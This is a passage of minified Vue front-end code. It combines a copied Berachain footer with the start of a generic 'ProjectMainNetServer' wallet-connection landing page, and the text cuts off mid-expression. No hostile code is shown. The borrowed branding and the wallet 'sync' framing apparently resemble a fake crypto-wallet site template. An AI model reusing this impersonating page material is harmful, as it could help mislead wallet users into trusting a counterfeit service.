    '<div class="flex flex-col gap-6"><div class="flex items-center gap-4"><svg width="60" height="31" viewBox="0 0 60 31" fill="none" xmlns="http://www.w3.org/2000/svg" class="h-5"><path d="M23.8432 13.3224C23.8021 13.1925 23.7733 13.0593 23.7511 12.9248C23.7409 12.8625 23.7291 12.8005 23.7155 12.739C23.6863 12.6052 23.6537 12.4722 23.6185 12.3399V12.3395C24.2015 11.4507 26.9888 6.815 23.8171 3.83959C20.2969 0.537306 16.1838 4.86572 16.1838 4.86572L16.1966 4.88494C14.3479 4.31926 12.3435 4.25284 10.3933 4.86553C10.3931 4.86553 10.3929 4.86553 10.3929 4.86553C10.3688 4.84016 6.26965 0.547008 2.75983 3.83959C-0.751098 7.13328 3.04015 12.4619 3.05997 12.4897C3.05997 12.4897 3.05997 12.4899 3.05997 12.4901C3.01958 12.6153 2.98698 12.7431 2.96548 12.8729C2.58567 15.1532 0 15.8569 0 19.8288C0 23.8007 2.70499 27.0677 8.22613 27.0677H10.4917C10.4917 27.0677 10.4918 27.0677 10.492 27.0677C10.5022 27.0822 11.4349 28.4136 13.3502 28.4121C15.1283 28.4108 16.3026 27.0791 16.3128 27.0677C16.3128 27.0677 16.3128 27.0677 16.3131 27.0677H18.4745C23.9957 27.0677 26.7007 23.8773 26.7007 19.8288C26.7007 16.13 24.4583 15.2653 23.8434 13.3224H23.8432Z" fill="currentColor"></path><path d="M59.7192 7.53367C59.7192 7.53367 60.1861 3.181 56.6372 2.24573V0.5H53.8889V2.20207C50.1452 3.03604 50.6277 7.53367 50.6277 7.53367V8.27995C50.6277 8.27995 50.145 12.7787 53.8902 13.6117H53.8898V17.3483C49.9438 18.0722 50.4424 22.7176 50.4424 22.7176V23.4639C50.4424 23.4639 49.9598 27.9615 53.7036 28.7953V30.4976H56.4519V28.7518C60.001 27.8166 59.534 23.4639 59.534 23.4639C59.689 23.4639 59.8148 23.3372 59.8148 23.1811V23.0005C59.8148 22.8443 59.689 22.7176 59.534 22.7176C59.534 22.7176 59.9969 18.4026 56.4979 17.4422V13.6117H56.4566C60.2017 12.7787 59.719 8.27995 59.719 8.27995C59.8741 8.27995 59.9999 8.15327 59.9999 7.99711V7.81651C59.9999 7.66035 59.8741 7.53367 59.719 7.53367H59.7192ZM57.4795 22.7176H57.228C57.073 22.7176 56.9472 22.8443 56.9472 23.0005V23.1811C56.9472 23.3372 57.073 23.4639 57.228 23.4639H57.4795C57.4795 26.1639 56.589 26.6182 56.2894 26.6947C56.2402 26.7072 56.1924 26.6705 56.1924 26.6194V25.7587C56.1924 25.283 55.8913 25.0223 55.5902 24.8805C55.2097 24.7014 54.7665 24.7014 54.3859 24.8805C54.0849 25.0223 53.7838 25.283 53.7838 25.7587V26.6194C53.7838 26.6697 53.7369 26.7074 53.6884 26.6951C53.3905 26.6199 52.4967 26.1692 52.4967 23.4639V22.7176C52.4967 20.0176 53.3871 19.5633 53.6867 19.4868C53.736 19.4743 53.7838 19.5111 53.7838 19.5622V20.4228C53.7838 20.8986 54.0849 21.1592 54.3859 21.301C54.7665 21.4801 55.2097 21.4801 55.5902 21.301C55.8913 21.1592 56.1924 20.8986 56.1924 20.4228V19.5622C56.1924 19.5118 56.2392 19.4741 56.2878 19.4864C56.5857 19.5616 57.4795 20.0124 57.4795 22.7176ZM57.4133 8.27995H57.6647C57.6647 10.9852 56.771 11.4361 56.4731 11.5111C56.4245 11.5235 56.3776 11.4858 56.3776 11.4354V10.5748C56.3776 10.099 56.0766 9.83836 55.7755 9.69657C55.3949 9.51746 54.9518 9.51746 54.5712 9.69657C54.2702 9.83836 53.9691 10.099 53.9691 10.5748V11.4354C53.9691 11.4865 53.9213 11.5233 53.872 11.5108C53.5724 11.4343 52.682 10.98 52.682 8.27995V7.53367C52.682 4.82841 53.5757 4.37747 53.8737 4.30247C53.9222 4.29016 53.9691 4.32803 53.9691 4.37822V5.23886C53.9691 5.71462 54.2702 5.97526 54.5712 6.11705C54.9518 6.29615 55.3949 6.29615 55.7755 6.11705C56.0766 5.97526 56.3776 5.71462 56.3776 5.23886V4.37822C56.3776 4.3271 56.4254 4.29035 56.4747 4.30285C56.7743 4.37934 57.6647 4.83364 57.6647 7.53367H57.4133C57.2582 7.53367 57.1324 7.66035 57.1324 7.81651V7.99711C57.1324 8.15327 57.2582 8.27995 57.4133 8.27995Z" fill="currentColor"></path><path d="M46.1387 15.2203C46.1387 15.2203 46.6239 10.6966 42.8447 9.88183V5.8176C46.5233 4.9495 46.0461 0.5 46.0461 0.5C46.0461 0.5 43.983 0.5 43.9916 0.5C43.9916 3.20526 43.0978 3.6562 42.7999 3.7312C42.7514 3.74351 42.7045 3.70564 42.7045 3.65545V2.7948C42.7045 2.31905 42.4034 2.05841 42.1023 1.91662C41.7218 1.73752 41.2786 1.73752 40.8981 1.91662C40.597 2.05841 40.2959 2.31905 40.2959 2.7948V3.65545C40.2959 3.70657 40.2481 3.74332 40.1988 3.73082C39.8993 3.65433 39.0088 3.20003 39.0088 0.5C39.0175 0.5 36.9543 0.5 36.9543 0.5C36.9543 0.5 36.4591 5.11722 40.3661 5.86238V9.87624C36.5595 10.6762 37.047 15.2201 37.047 15.2201V15.9664C37.047 15.9664 36.5595 20.5103 40.3661 21.3103V25.1376C36.4591 25.883 36.9543 30.5 36.9543 30.5C36.9543 30.5 39.0174 30.5 39.0088 30.5C39.0088 27.7947 39.9026 27.3438 40.2005 27.2688C40.2491 27.2565 40.2959 27.2942 40.2959 27.3445V28.2052C40.2959 28.6809 40.597 28.9416 40.8981 29.0834C41.2786 29.2625 41.7218 29.2625 42.1023 29.0834C42.4034 28.9416 42.7045 28.6809 42.7045 28.2052V27.3445C42.7045 27.2934 42.7523 27.2567 42.8016 27.2692C43.1011 27.3457 43.9916 27.8 43.9916 30.5C43.9829 30.5 46.0461 30.5 46.0461 30.5C46.0461 30.5 46.5233 26.0505 42.8447 25.1824V21.3047C46.6239 20.49 46.1387 15.9662 46.1387 15.9662C46.2938 15.9662 46.4196 15.8396 46.4196 15.6834V15.5028C46.4196 15.3466 46.2938 15.22 46.1387 15.22V15.2203ZM43.8328 15.9666H44.0842C44.0842 18.6719 43.1905 19.1228 42.8925 19.1978C42.844 19.2101 42.7971 19.1724 42.7971 19.1221V18.2614C42.7971 17.7857 42.496 17.525 42.195 17.3832C41.8144 17.2041 41.3713 17.2041 40.9907 17.3832C40.6896 17.525 40.3886 17.7857 40.3886 18.2614V19.1221C40.3886 19.1732 40.3408 19.2099 40.2915 19.1974C39.9919 19.1209 39.1015 18.6666 39.1015 15.9666V15.2203C39.1015 12.5151 39.9952 12.0641 40.2931 11.9891C40.3417 11.9768 40.3886 12.0147 40.3886 12.0649V12.9255C40.3886 13.4013 40.6896 13.6619 40.9907 13.8037C41.3713 13.9828 41.8144 13.9828 42.195 13.8037C42.496 13.6619 42.7971 13.4013 42.7971 12.9255V12.0649C42.7971 12.0138 42.8449 11.977 42.8942 11.9895C43.1938 12.066 44.0842 12.5203 44.0842 15.2203H43.8328C43.6777 15.2203 43.5519 15.347 43.5519 15.5032V15.6838C43.5519 15.8399 43.6777 15.9666 43.8328 15.9666Z" fill="currentColor"></path></svg><span class="font-bold capitalize">Berachain</span></div><p class="text-base leading-7">Berachain is a high-performance EVM-identical Layer 1 blockchain that uses the novel Proof of Liquidity consensus mechanism to align liquidity and security at the network level.</p><a class="no-underline text-base capitalize text-[#afabab]" target="_blank" href="/tos">Terms of Service</a></div><div class="grid grid-cols-1 gap-x-10 gap-y-8 sm:grid-cols-2"><div><p class="text-lg font-bold capitalize">Ecosystem</p><div class="relative mt-5 flex flex-col gap-4"><a class="no-underline text-base capitalize text-[#afabab]" href="https://hub.berachain.com">BeraHub</a><a class="no-underline text-base capitalize text-[#afabab]" href="https://honey.berachain.com">Honey</a><a class="no-underline text-base capitalize text-[#afabab]" href="https://berascan.com">Berascan</a></div></div><div><p class="text-lg font-bold capitalize">Resources</p><div class="mt-5 flex flex-col gap-4"><a class="no-underline text-base capitalize text-[#afabab]" href="https://www.berachain.com">Foundation</a><a class="no-underline text-base capitalize text-[#afabab]" href="https://docs.berachain.com">Docs</a><a class="no-underline text-base capitalize text-[#afabab]" href="https://careers.berachain.com">Careers</a><a class="no-underline text-base capitalize text-[#afabab]" href="https://blog.berachain.com">BLOG</a><a class="no-underline text-base capitalize text-[#afabab]" href="https://drive.google.com/drive/folders/12t_a4Rci2txC3uVj9JyXXsSRCqWfd4GG">BRAND KIT</a></div></div></div><div class="flex gap-x-8 gap-y-2"><a class="no-underline" href="https://x.com/berachain"><svg xmlns="http://www.w3.org/2000/svg" width="24" height="24" viewBox="0 0 24 24" fill="none" class="size-6"><path d="M0.0560763 2L8.93612 13.8735L0 23.5271H2.01116L9.83472 15.0752L16.1559 23.5271H23L13.6203 10.9858L21.938 2H19.9268L12.7217 9.78403L6.90014 2H0.0560763ZM3.01364 3.48142H6.15782L20.042 22.0454H16.8978L3.01364 3.48142Z" fill="currentColor"></path></svg></a><a class="no-underline" href="https://discord.com/invite/berachain"><svg xmlns="http://www.w3.org/2000/svg" width="24" height="24" viewBox="0 0 24 24" fill="none" class="size-6"><path d="M20.3303 4.52336C18.7535 3.80145 17.0888 3.2893 15.3789 3C15.1449 3.41829 14.9332 3.84865 14.7446 4.28928C12.9232 4.01482 11.071 4.01482 9.24961 4.28928C9.06095 3.84869 8.84924 3.41834 8.61535 3C6.90433 3.29174 5.2386 3.80511 3.66019 4.52713C0.526644 9.16327 -0.322811 13.6843 0.101917 18.1411C1.937 19.4969 3.99098 20.5281 6.17458 21.1897C6.66626 20.5284 7.10134 19.8268 7.47519 19.0925C6.76511 18.8273 6.07975 18.5001 5.42706 18.1146C5.59884 17.9901 5.76684 17.8617 5.92918 17.7371C7.82837 18.6303 9.90124 19.0933 12 19.0933C14.0987 19.0933 16.1715 18.6303 18.0707 17.7371C18.235 17.8711 18.403 17.9995 18.5729 18.1146C17.9189 18.5007 17.2323 18.8285 16.5209 19.0944C16.8943 19.8284 17.3294 20.5293 17.8216 21.1897C20.007 20.5307 22.0626 19.5001 23.898 18.143C24.3963 12.9745 23.0467 8.49503 20.3303 4.52336ZM8.01318 15.4002C6.82961 15.4002 5.85179 14.3261 5.85179 13.0047C5.85179 11.6833 6.79563 10.5998 8.0094 10.5998C9.22318 10.5998 10.1934 11.6833 10.1727 13.0047C10.1519 14.3261 9.21941 15.4002 8.01318 15.4002ZM15.9867 15.4002C14.8013 15.4002 13.8272 14.3261 13.8272 13.0047C13.8272 11.6833 14.7711 10.5998 15.9867 10.5998C17.2024 10.5998 18.1651 11.6833 18.1444 13.0047C18.1236 14.3261 17.193 15.4002 15.9867 15.4002Z" fill="currentColor"></path></svg></a><a class="no-underline" href="https://t.me/BerachainPortal"><svg xmlns="http://www.w3.org/2000/svg" width="24" height="20" viewBox="0 0 24 20" fill="none" class="size-6"><path d="M9.3467 13.1499L8.84089 18.5256C8.84089 18.5256 8.62916 20.1728 10.276 18.5256C11.9228 16.8784 13.4991 15.6083 13.4991 15.6083" fill="currentColor"></path><path d="M5.9007 11.5396L0.480567 9.77363C0.480567 9.77363 -0.167199 9.51082 0.0413813 8.91488C0.0843189 8.79198 0.170934 8.68742 0.43004 8.50771C1.631 7.67061 22.6588 0.112668 22.6588 0.112668C22.6588 0.112668 23.2525 -0.087399 23.6026 0.0456705C23.6893 0.0724855 23.7672 0.12183 23.8285 0.188656C23.8898 0.255481 23.9323 0.337388 23.9515 0.426001C23.9893 0.582514 24.0052 0.743539 23.9985 0.904422C23.9969 1.0436 23.98 1.1726 23.9672 1.37488C23.8392 3.44126 20.0066 18.8633 20.0066 18.8633C20.0066 18.8633 19.7773 19.7657 18.9558 19.7966C18.7539 19.8031 18.5527 19.7689 18.3643 19.696C18.1759 19.6232 18.0041 19.5131 17.8592 19.3724C16.247 17.9856 10.6747 14.2408 9.44342 13.4172C9.41565 13.3983 9.39225 13.3736 9.37482 13.3449C9.35739 13.3162 9.34632 13.284 9.34237 13.2506C9.32516 13.1638 9.41954 13.0563 9.41954 13.0563C9.41954 13.0563 19.1223 4.43178 19.3805 3.52639C19.4005 3.45625 19.325 3.42164 19.2236 3.45236C18.5791 3.68944 7.40759 10.7443 6.17461 11.523C6.08586 11.5498 5.99205 11.5555 5.9007 11.5396Z" fill="currentColor"></path></svg></a><a class="no-underline" href="https://github.com/berachain"><svg xmlns="http://www.w3.org/2000/svg" width="24" height="24" viewBox="0 0 24 24" fill="none" class="size-6"><path fill-rule="evenodd" clip-rule="evenodd" d="M12 1C5.37 1 0 6.27642 0 12.7909C0 18.0083 3.435 22.4152 8.205 23.9775C8.805 24.0806 9.03 23.7269 9.03 23.4174C9.03 23.1374 9.015 22.2088 9.015 21.2214C6 21.7667 5.22 20.4992 4.98 19.8359C4.845 19.4969 4.26 18.4505 3.75 18.1705C3.33 17.9494 2.73 17.4041 3.735 17.3893C4.68 17.3746 5.355 18.2442 5.58 18.5979C6.66 20.3813 8.385 19.8801 9.075 19.5706C9.18 18.8042 9.495 18.2884 9.84 17.9936C7.17 17.6988 4.38 16.6819 4.38 12.1719C4.38 10.8896 4.845 9.82842 5.61 9.00306C5.49 8.70829 5.07 7.49972 5.73 5.87848C5.73 5.87848 6.735 5.56897 9.03 7.08704C9.99 6.82175 11.01 6.6891 12.03 6.6891C13.05 6.6891 14.07 6.82175 15.03 7.08704C17.325 5.55423 18.33 5.87848 18.33 5.87848C18.99 7.49972 18.57 8.70829 18.45 9.00306C19.215 9.82842 19.68 10.8749 19.68 12.1719C19.68 16.6966 16.875 17.6988 14.205 17.9936C14.64 18.3621 15.015 19.0695 15.015 20.1749C15.015 21.7519 15 23.0195 15 23.4174C15 23.7269 15.225 24.0954 15.825 23.9775C20.565 22.4152 24 17.9936 24 12.7909C24 6.27642 18.63 1 12 1Z" fill="currentColor"></path></svg></a></div>',
    3,
  ),
  f3 = {
    class: "no-underline flex items-center justify-center gap-2 w-fit",
    target: "_blank",
    href: "https://clique.tech",
  },
  h3 = p(
    "span",
    { class: "text-nowrap font-medium text-base text-[#afabab]" },
    "Powered by",
    -1,
  ),
  u3 = {
    viewBox: "0 0 80 22",
    fill: "none",
    xmlns: "http://www.w3.org/2000/svg",
    class: "text-white h-[22px]",
    style: { "aspect-ratio": "80 / 22" },
  },
  d3 = J(
    '<g clip-path="url(#clip0_6597_8507)"><path d="M80.3391 3.97186C80.3235 3.82305 80.1974 3.70703 80.0441 3.70703H75.5546H73.7443H69.2549C69.0909 3.70703 68.9583 3.8397 68.9583 4.00363V7.18758C68.9583 7.21179 68.9613 7.23449 68.9668 7.25719C68.9663 9.87618 68.9658 12.4952 68.9658 15.1142C68.9613 15.1353 68.9583 15.157 68.9583 15.1797V18.3637C68.9583 18.5276 69.0909 18.6603 69.2549 18.6603H73.7443H75.5546H80.0441C80.208 18.6603 80.3407 18.5276 80.3407 18.3637V18.3021C80.3407 17.261 80.3407 16.2204 80.3407 15.1792C80.3407 15.1596 80.3407 15.1399 80.3407 15.1202C80.3341 15.1031 80.327 15.0864 80.32 15.0708C80.3134 15.0546 80.3059 15.0395 80.2968 15.0249C80.2095 14.8655 80.0814 14.7954 79.8741 14.7903C79.8171 14.7888 79.7601 14.7898 79.7031 14.7898C77.7328 14.7898 75.763 14.7898 73.7932 14.7898C73.6923 14.7898 73.5914 14.7883 73.4915 14.7706C73.2272 14.7242 73.093 14.5714 73.089 14.302C73.086 14.0831 73.0875 13.8637 73.0885 13.6448C73.09 13.2871 73.2494 13.1242 73.6081 13.1116C73.6605 13.1096 73.7135 13.1106 73.766 13.1106C74.9942 13.1106 76.223 13.1106 77.4513 13.1106C77.9779 13.1106 78.5045 13.1121 79.0307 13.1101C79.3237 13.1085 79.5079 12.9552 79.5694 12.6707C79.587 12.589 79.5916 12.5058 79.5916 12.4225C79.5916 11.5902 79.5916 10.7574 79.5916 9.92511C79.5916 9.8328 79.5845 9.7415 79.5623 9.6512C79.5013 9.40151 79.3353 9.26179 79.0776 9.24363C79.016 9.23959 78.955 9.2411 78.8935 9.2411C77.1779 9.2411 75.4623 9.2411 73.7468 9.2411C73.6636 9.2411 73.5798 9.24363 73.4971 9.23102C73.2308 9.19066 73.093 9.03832 73.0885 8.76896C73.084 8.50161 73.085 8.23427 73.088 7.96743C73.091 7.71017 73.2383 7.54169 73.4936 7.49528C73.5385 7.48721 73.5834 7.48469 73.6287 7.48368H73.7433H75.5536H80.043C80.207 7.48368 80.3396 7.35102 80.3396 7.18708V7.15278C80.3396 6.10256 80.3396 5.05284 80.3396 4.00263C80.3396 3.99203 80.3396 3.98144 80.3396 3.97085C80.3402 3.97186 80.3402 3.97186 80.3391 3.97186Z" fill="currentColor"></path><path d="M66.0193 9.62753V3.98652C66.0193 3.83166 65.8937 3.70605 65.7389 3.70605H62.1857C62.0308 3.70605 61.9052 3.83166 61.9052 3.98652V4.07277C61.8997 4.09194 61.9022 4.11363 61.9052 4.13532V6.21003V9.62753H61.9088C61.9088 10.0982 61.9088 10.5693 61.9088 11.0399H61.9052V12.6763C61.9052 14.0186 60.8172 15.1071 59.4744 15.1071C58.1321 15.1071 57.0436 14.0191 57.0436 12.6763V11.0399H57.0375C57.0375 10.5693 57.0375 10.0982 57.0375 9.62753H57.0436V6.21003V3.98652C57.0436 3.83166 56.918 3.70605 56.7631 3.70605H53.2099C53.055 3.70605 52.9294 3.83166 52.9294 3.98652V9.62702C52.9294 10.2571 52.9294 10.8876 52.9294 11.5176C52.9294 11.5181 52.9294 11.5191 52.9294 11.5196V12.8327C52.9294 12.8332 52.9294 12.8332 52.9294 12.8332C52.9294 12.877 52.9294 12.9209 52.9294 12.9648C52.9294 12.9966 52.9315 13.0284 52.934 13.0597C52.9385 13.1812 52.9466 13.3018 52.9582 13.4213C52.9577 13.4254 52.9577 13.4299 52.9577 13.4339C52.9567 13.444 52.9587 13.4521 52.9622 13.4597C53.0384 14.1961 53.2472 14.8927 53.5645 15.5258C53.5701 15.5409 53.5771 15.5556 53.5857 15.5687C53.6094 15.6151 53.6336 15.661 53.6583 15.7064C53.6654 15.7321 53.6765 15.7553 53.6957 15.7735C53.7234 15.8229 53.7522 15.8723 53.7809 15.9213C53.7885 15.949 53.8016 15.9732 53.8243 15.9924C53.8702 16.067 53.9181 16.1407 53.9671 16.2133C53.9797 16.2517 53.9993 16.285 54.0326 16.3082C54.0452 16.3258 54.0579 16.343 54.0705 16.3606C54.0785 16.4025 54.0952 16.4378 54.1391 16.4534C54.1915 16.5231 54.245 16.5911 54.3005 16.6582C54.305 16.69 54.3217 16.7102 54.3514 16.7188C54.4104 16.7884 54.4705 16.8565 54.5325 16.9236C54.6107 17.0426 54.7076 17.143 54.8271 17.2202C54.8735 17.2635 54.9204 17.3064 54.9678 17.3483C54.9941 17.3977 55.0314 17.4335 55.0844 17.4487C55.1086 17.4689 55.1328 17.489 55.157 17.5087C55.1696 17.5324 55.1888 17.5491 55.2155 17.5561C55.2286 17.5662 55.2417 17.5768 55.2544 17.5869C55.2639 17.6177 55.2897 17.6288 55.3184 17.6363C55.3573 17.6656 55.3961 17.6943 55.4354 17.7231C55.4511 17.7407 55.4697 17.7544 55.4914 17.7629C55.5192 17.7826 55.5474 17.8018 55.5752 17.8209C55.5853 17.8366 55.6009 17.8457 55.6196 17.8502C55.7225 17.9188 55.8274 17.9839 55.9343 18.0464C55.9464 18.058 55.9605 18.0656 55.9762 18.0706C56.7913 18.5347 57.725 18.8137 58.7203 18.8515C58.7475 18.8575 58.7753 18.8565 58.8035 18.8545C58.8529 18.8555 58.9024 18.8565 58.9518 18.8565H59.9955C60.0504 18.8565 60.1059 18.8555 60.1604 18.854C60.1917 18.8565 60.223 18.858 60.2537 18.8505C61.3186 18.8056 62.3118 18.4843 63.1638 17.9561C63.1839 17.9531 63.2006 17.944 63.2117 17.9264C63.2642 17.8931 63.3156 17.8598 63.3671 17.825C63.3817 17.823 63.3938 17.8164 63.4009 17.8018C63.4276 17.7831 63.4548 17.7649 63.4811 17.7463C63.5033 17.7422 63.5209 17.7317 63.5315 17.7095C63.6011 17.659 63.6697 17.6071 63.7373 17.5536C63.7721 17.542 63.8009 17.5213 63.8195 17.4875C63.8422 17.4689 63.8644 17.4497 63.8871 17.4305C63.929 17.43 63.9532 17.4098 63.9587 17.369C63.9749 17.3549 63.9915 17.3402 64.0077 17.3256C64.0369 17.3205 64.0561 17.3044 64.0642 17.2746C64.0828 17.2575 64.101 17.2403 64.1192 17.2232C64.1641 17.2207 64.1943 17.202 64.1953 17.1501C64.1989 17.1465 64.2024 17.143 64.2059 17.14C64.2634 17.1344 64.2947 17.1031 64.2997 17.0461C64.3033 17.0426 64.3073 17.0386 64.3108 17.035C64.3709 17.0295 64.4021 16.9952 64.4062 16.9352C64.4153 16.9251 64.4248 16.9155 64.4339 16.9054C64.4647 16.8973 64.4813 16.8777 64.4859 16.8484C64.5 16.8328 64.5141 16.8166 64.5282 16.8005C64.5701 16.7949 64.5903 16.7697 64.5908 16.7278C64.6014 16.7152 64.612 16.7031 64.6226 16.6905C64.666 16.6764 64.6932 16.6487 64.6952 16.6012C64.7053 16.5886 64.7154 16.576 64.7255 16.5634C64.8122 16.4898 64.8859 16.406 64.9237 16.2971C64.9353 16.2809 64.9464 16.2643 64.9575 16.2481C65.0009 16.237 65.015 16.2058 65.014 16.1649C65.0221 16.1533 65.0296 16.1412 65.0372 16.1296C65.0831 16.1003 65.1068 16.058 65.1154 16.0065C65.1356 15.9742 65.1552 15.9419 65.1744 15.9097C65.2087 15.8834 65.2254 15.8461 65.2355 15.8047C65.2592 15.7629 65.2829 15.7205 65.3056 15.6776C65.3147 15.6645 65.3217 15.6509 65.3273 15.6363C65.7681 14.7989 66.0178 13.8456 66.0178 12.8342V11.5211C66.0178 11.502 66.0163 11.4833 66.0143 11.4652C66.0143 10.8528 66.0143 10.2409 66.0143 9.62854H66.0193V9.62753Z" fill="currentColor"></path><path d="M32.8291 18.6153H29.8979C29.5725 18.6153 29.3087 18.3515 29.3087 18.0261V4.29816C29.3087 3.9728 29.5725 3.70898 29.8979 3.70898H32.8291C33.1545 3.70898 33.4183 3.9728 33.4183 4.29816V18.0261C33.4178 18.3515 33.1545 18.6153 32.8291 18.6153Z" fill="currentColor"></path><path d="M27.3232 14.8331H20.6976V4.17054C20.6976 3.9158 20.4908 3.70898 20.236 3.70898H17.0496C16.7948 3.70898 16.588 3.9158 16.588 4.17054V18.1538C16.588 18.4085 16.7948 18.6153 17.0496 18.6153H18.292H20.236H27.3232C27.578 18.6153 27.7848 18.4085 27.7848 18.1538V15.2942C27.7848 15.0399 27.578 14.8331 27.3232 14.8331Z" fill="currentColor"></path><path d="M49.0787 15.6358C49.0756 15.6212 49.0726 15.6071 49.0701 15.5934C49.0287 15.3609 49.0913 15.1208 49.232 14.9306C50.1339 13.7094 50.4527 12.6375 50.5637 12.0892C50.6121 11.7431 50.6373 11.39 50.6373 11.0309C50.6373 6.84162 47.241 3.44531 43.0518 3.44531C38.8625 3.44531 35.4662 6.84162 35.4662 11.0309C35.4662 15.2202 38.8625 18.6165 43.0518 18.6165C43.7267 18.6165 44.3804 18.5277 45.0034 18.3627C45.0049 18.3683 45.0059 18.3723 45.0059 18.3723C45.0059 18.3723 49.6199 19.7701 50.2863 18.3723C50.2863 18.3723 50.368 18.2033 50.1687 17.9375C49.9791 17.6843 49.2537 16.683 49.0787 15.6358ZM43.0563 14.5735C41.0996 14.5735 39.5132 12.9871 39.5132 11.0304C39.5132 9.07371 41.0996 7.48729 43.0563 7.48729C45.013 7.48729 46.5994 9.07371 46.5994 11.0304C46.5994 12.9871 45.0135 14.5735 43.0563 14.5735Z" fill="currentColor"></path><path d="M14.7212 13.9154L11.9882 12.8768C11.73 12.7784 11.4359 12.8803 11.2997 13.1209C10.6384 14.2881 9.39294 15.0751 7.96491 15.0751C5.8448 15.0751 4.12622 13.3413 4.12622 11.2026C4.12622 9.06379 5.8448 7.33007 7.96491 7.33007C9.39899 7.33007 10.6495 8.12354 11.3083 9.29936C11.447 9.54703 11.7506 9.64993 12.0129 9.54199L14.753 8.4161C15.0587 8.2905 15.1903 7.93085 15.0405 7.63576C14.5512 6.67129 13.8667 5.82082 13.0379 5.13379C12.9809 5.07579 10.5234 2.61115 5.44882 2.02451C5.44882 2.02451 0.430277 1.75615 0.807084 2.99553C1.14404 4.10476 1.84671 4.85333 0.792456 7.72958C0.705694 7.90613 0.625995 8.08621 0.552853 8.26932C0.486268 8.43578 0.294081 9.02596 0.267851 9.12331C0.0933189 9.76999 0 10.45 0 11.1511C0 15.4862 3.5547 19 7.94019 19C11.0323 19 13.7113 17.2522 15.0224 14.7018C15.1767 14.4026 15.0365 14.0354 14.7212 13.9154Z" fill="currentColor"></path></g><defs><clipPath id="clip0_6597_8507"><rect width="80" height="22" fill="white"></rect></clipPath></defs>',
    2,
  ),
  p3 = [d3],
  g3 = p(
    "p",
    { class: "text-base text-[#afabab]" },
    "\xA9 2025 Berachain | All rights reserved (not really)",
    -1,
  ),
  m3 = p(
    "p",
    { class: "text-lg font-bold" },
    "Made with \u2764\uFE0F at Berachain",
    -1,
  );
function b3(e, t) {
  return (
    ee(),
    ue("footer", a3, [
      p("div", l3, [
        c3,
        p("div", null, [p("a", f3, [h3, (ee(), ue("svg", u3, p3))])]),
        g3,
        m3,
      ]),
    ])
  );
}
var w3 = Xt(s3, [["render", b3]]);
const y3 = {
  name: "App",
  components: { myfooter: w3 },
  data() {
    return { isbera: !1 };
  },
};
function v3(e, t, r, n, o, i) {
  const a = ei("router-view"),
    l = ei("myfooter");
  return (
    ee(),
    ue("div", null, [
      p("main", null, [
        ve(a),
        o.isbera ? (ee(), Vi(l, { key: 0 })) : Pe("", !0),
      ]),
    ])
  );
}
var x3 = Xt(y3, [["render", v3]]),
  Ja = "/assets/logo.648f8138.svg",
  C3 = "/assets/sync.43f58224.png",
  _3 = "/assets/synth.fe1a15bc.jpg";
const L3 = {
    data: function () {
      return { menu: !1 };
    },
    methods: {
      goregistry() {
        this.$router.push("registry");
      },
    },
  },
  k3 = {
    "data-new-gr-c-s-check-loaded": "14.1207.0",
    "data-gr-ext-installed": "",
    style: { "user-select": "text" },
  },
  E3 = p(
    "div",
    { class: "my_noscrollbar_scroll_bar_iframe", "data-name": "iframe_sb" },
    null,
    -1,
  ),
  A3 = p("div", { style: { opacity: "1" } }, null, -1),
  I3 = { id: "root" },
  S3 = { class: "bg-black text-white" },
  T3 = { class: "sticky top-0 pt-4 px-4" },
  M3 = {
    class:
      "max-w-screen-xl flex flex-wrap items-center justify-between mx-auto p-4 border rounded-full bg-black",
  },
  N3 = p(
    "a",
    { href: "#", class: "flex items-center space-x-1 rtl:space-x-reverse" },
    [
      p("img", { src: Ja, class: "h-8 w-8 rounded-full", alt: "Logo" }),
      p(
        "span",
        { class: "self-center text-xl font-bold whitespace-nowrap" },
        "ProjectMainNetServer",
      ),
    ],
    -1,
  ),
  R3 = { class: "inline-block text-left" },
  j3 = { class: "text-white fill-white opacity-1 h-6 w-6" },
  P3 = { key: 0, xmlns: "http://www.w3.org/2000/svg", viewBox: "0 0 24 24" },
  O3 = p(
    "path",
    { d: "M3,6H21V8H3V6M3,11H21V13H3V11M3,16H21V18H3V16Z" },
    null,
    -1,
  ),
  D3 = [O3],
  B3 = { key: 1, xmlns: "http://www.w3.org/2000/svg", viewBox: "0 0 24 24" },
  F3 = p(
    "path",
    {
      d: "M19,6.41L17.59,5L12,10.59L6.41,5L5,6.41L10.59,12L5,17.59L6.41,19L12,13.41L17.59,19L19,17.59L13.41,12L19,6.41Z",
    },
    null,
    -1,
  ),
  H3 = [F3],
  $3 = {
    key: 0,
    class:
      "absolute right-0 left-0 divide-y divide-gray-200 bg-black shadow-lg mt-2.5 w-full py-6 z-[5] focus:outline-none",
    "aria-labelledby": "headlessui-menu-button-:r0:",
    id: "headlessui-menu-items-:r1r:",
    role: "menu",
    tabindex: "0",
    "data-headlessui-state": "open",
  },
  z3 = {
    class: "flex flex-col items-center gap-3 container mx-auto py-8",
    role: "none",
  },
  U3 = p(
    "a",
    {
      href: "#",
      class:
        "inline-block py-2.5 px-6 text-base hover:underline transition-all ease-in duration-200",
      id: "headlessui-menu-item-:r1s:",
      role: "menuitem",
      tabindex: "-1",
    },
    "Get Started",
    -1,
  ),
  V3 = {
    class:
      "max-w-screen-xl mx-auto p-4 mt-8 mb-16 flex flex-col md:flex-row justify-between items-center gap-8",
  },
  W3 = { class: "w-full md:w-1/2" },
  K3 = p(
    "span",
    { class: "text-xs bg-[#0077e4]/30 rounded px-3 py-1.5 font-medium" },
    "Simplify Your Crypto Experience",
    -1,
  ),
  Z3 = p(
    "h2",
    { class: "text-5xl lg:text-7xl font-black my-6" },
    "Web3 Connection Made Easy",
    -1,
  ),
  q3 = p(
    "p",
    { class: "text-gray-400 mb-8" },
    "The communications protocol for web3, ProjectMainNetServer brings the ecosystem together by enabling wallets and apps to securely connect and interact.",
    -1,
  ),
  G3 = { class: "flex flex-wrap gap-4" },
  X3 = p(
    "div",
    {
      class:
        "w-full md:w-3/5 bg-gradient-to-br from-black rounded-lg from-30% via-[#0077e4]/50 via-50% to-black to-20% flex justify-center items-center",
    },
    [p("img", { src: C3, class: "max-h-[75vh] rounded-2xl" })],
    -1,
  ),
  Y3 = J(
    '<section class="mt-8 mb-16 max-w-screen-xl p-4 mx-auto"><h3 class="font-bold text-4xl md:text-[50px] leading-none mb-8">We make it easy for you to plug into web3. </h3><img src="' +
      _3 +
